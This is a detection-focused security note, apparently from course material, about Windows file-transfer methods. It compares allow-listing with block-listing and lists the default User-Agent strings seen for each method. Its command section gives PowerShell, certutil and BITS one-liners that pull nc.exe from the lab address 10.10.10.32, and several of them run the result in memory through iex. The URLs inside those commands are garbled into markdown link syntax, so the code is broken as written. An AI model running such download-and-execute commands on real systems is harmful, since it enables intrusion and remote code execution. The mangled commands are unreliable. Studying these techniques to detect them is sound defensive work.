## File Transfer Detection Considerations

### 1. Command-Line Detection: Blacklisting vs. Whitelisting

* **Blacklisting (Weak):** Blocking specific known malicious command strings is easy to bypass using simple case obfuscation (e.g., `cErTuTiL.eXe`) or alternative syntax.
* **Whitelisting (Robust):** Allowing only pre-approved command lines in an environment takes initial effort to build, but it is far more effective and immediately alerts defenders when an unusual command executes.

---

### 2. HTTP User-Agent String Analysis

* **What is a User-Agent?** When an HTTP client connects to a web server, it sends a `User-Agent` header to identify itself (such as Chrome, Firefox, `curl`, Python scripts, or Windows utilities).
* **How Defenders Hunt Anomalies:** Organizations baseline legitimate User-Agent strings (approved browsers, Windows Update, antivirus updaters) inside a **SIEM** to filter out normal traffic and flag unusual or legacy User-Agents associated with command-line downloaders.

---

### 3. Default User-Agents Observed from Windows Transfer Techniques

*(Tested on Windows 10, version 10.0.14393, with PowerShell 5)*

| Transfer Technique | Observed HTTP Method & `User-Agent` Header |
| :--- | :--- |
| **`Invoke-WebRequest` / `Invoke-RestMethod`** | `GET` — `Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.14393.0` |
| **`WinHttp.WinHttpRequest.5.1` (COM)** | `GET` — `Mozilla/4.0 (compatible; Win32; WinHttp.WinHttpRequest.5)` |
| **`Msxml2.XMLHTTP` (COM)** | `GET` — `Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; Win64; x64; Trident/7.0; .NET4.0C; .NET4.0E)` |
| **`certutil.exe`** | `GET` — `Microsoft-CryptoAPI/10.0` |
| **`Start-BitsTransfer` (BITS)** | `HEAD` (initial check) — `Microsoft BITS/7.8` |

---

### 4. Working Client Commands & Observed Server Headers

#### A. `Invoke-WebRequest` & `Invoke-RestMethod`

**Client (PowerShell):**

```powershell
Invoke-WebRequest [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe) -OutFile "C:\Users\Public\nc.exe"
```

```powershell
Invoke-RestMethod [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe) -OutFile "C:\Users\Public\nc.exe"
```

**Observed Server Request:**

```http
GET /nc.exe HTTP/1.1
User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.14393.0
```

---

#### B. `WinHttp.WinHttpRequest.5.1` (In-Memory Execution via COM Object)

**Client (PowerShell):**

```powershell
$h=new-object -com WinHttp.WinHttpRequest.5.1; $h.open('GET','[http://10.10.10.32/nc.exe',$false](http://10.10.10.32/nc.exe',$false)); $h.send(); iex$h.ResponseText
```

**Observed Server Request:**

```http
GET /nc.exe HTTP/1.1
Connection: Keep-Alive
Accept: */*
User-Agent: Mozilla/4.0 (compatible; Win32; WinHttp.WinHttpRequest.5)
```

---

#### C. `Msxml2.XMLHTTP` (In-Memory Execution via COM Object)

**Client (PowerShell):**

```powershell
$h=New-Object -ComObject Msxml2.XMLHTTP; $h.open('GET','[http://10.10.10.32/nc.exe',$false](http://10.10.10.32/nc.exe',$false)); $h.send(); iex$h.responseText
```

**Observed Server Request:**

```http
GET /nc.exe HTTP/1.1
Accept: */*
Accept-Language: en-us
UA-CPU: AMD64
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; Win64; x64; Trident/7.0; .NET4.0C; .NET4.0E)
```

---

#### D. `certutil.exe`

**Client (CMD):**

```cmd
certutil -urlcache -split -f [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe)
```

```cmd
certutil -verifyctl -split -f [http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe)
```

**Observed Server Request:**

```http
GET /nc.exe HTTP/1.1
Cache-Control: no-cache
Connection: Keep-Alive
Pragma: no-cache
Accept: */*
User-Agent: Microsoft-CryptoAPI/10.0
```

---

#### E. BITS (`Start-BitsTransfer` + PowerShell Execution)

**Client (PowerShell):**

```powershell
Import-Module bitstransfer; Start-BitsTransfer '[http://10.10.10.32/nc.exe](http://10.10.10.32/nc.exe)' $env:temp\t; $r=gc$env:temp\t; rm $env:temp\t; iex$r
```

**Observed Server Request:**

```http
HEAD /nc.exe HTTP/1.1
Connection: Keep-Alive
Accept: */*
Accept-Encoding: identity
User-Agent: Microsoft BITS/7.8
```
